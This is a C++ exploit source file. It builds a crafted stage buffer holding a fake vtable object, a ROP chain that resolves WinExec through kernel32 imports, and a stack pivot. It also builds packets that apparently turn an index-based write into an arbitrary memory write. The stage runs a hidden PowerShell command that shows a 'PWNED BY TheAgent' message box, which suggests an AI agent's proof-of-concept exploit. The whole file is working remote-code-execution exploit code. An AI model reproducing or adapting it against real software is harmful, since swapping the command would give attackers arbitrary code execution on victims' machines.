#include "packets.h"
#include <cstring>

static inline void put32(std::vector<uint8_t>& b, size_t off, uint32_t v) {
    if (off + 4 <= b.size()) memcpy(&b[off], &v, 4);
}
static inline void put32_va(std::vector<uint8_t>& b, uint32_t va, uint32_t v) { put32(b, va - PAY_BASE, v); }
static inline void put_va(std::vector<uint8_t>& b, uint32_t va, const void* p, size_t n) {
    if (va - PAY_BASE + n <= b.size()) memcpy(&b[va - PAY_BASE], p, n);
}

std::vector<uint8_t> build_stage() {
    static const char kCmd[] =
        "powershell -w hidden -nop -c \"Add-Type -AssemblyName System.Windows.Forms; "
        "[System.Windows.Forms.MessageBox]::Show('PWNED BY TheAgent </3','PWNED BY TheAgent </3')\"";
    std::vector<uint8_t> s(STAGE_END - PAY_BASE, 0);
    put32_va(s, FAKE_OBJ, VT);
    uint32_t chain[] = {
        G_POP_ECX, IAT_LL, G_DEREF, G_JMP_EAX,
        G_POP_ECX, P_K32, VT + 0x34, G_STORE,
        G_POP_ECX, IAT_GPA, G_DEREF, G_JMP_EAX,
        G_JMP_EAX,
        0,
        P_WINEXEC,
        G_EXIT,
        P_CMD,
        1,
    };
    for (size_t i = 0; i < sizeof(chain) / 4; i++) put32_va(s, VT + (uint32_t)i * 4, chain[i]);
    put32_va(s, VT + 0x9c, PIVOT);
    put_va(s, P_K32, "kernel32.dll", 13);
    put_va(s, P_WINEXEC, "WinExec", 8);
    put_va(s, P_CMD, kCmd, sizeof(kCmd));
    put32(s, 0, 0xDEADBEEF);
    return s;
}

std::vector<uint8_t> build_cmd2(uint32_t target, uint32_t value, uint8_t flag) {
    uint32_t idx = (uint32_t)(((int64_t)target - 0x52c0a8) / 4);
    std::vector<uint8_t> p(13);
    uint32_t cmd = 2;
    memcpy(&p[0], &cmd, 4);
    memcpy(&p[4], &idx, 4);
    memcpy(&p[8], &value, 4);
    p[12] = flag;
    return p;
}
std::vector<uint8_t> build_cmd0() {
    std::vector<uint8_t> p(8, 0);
    return p;
}
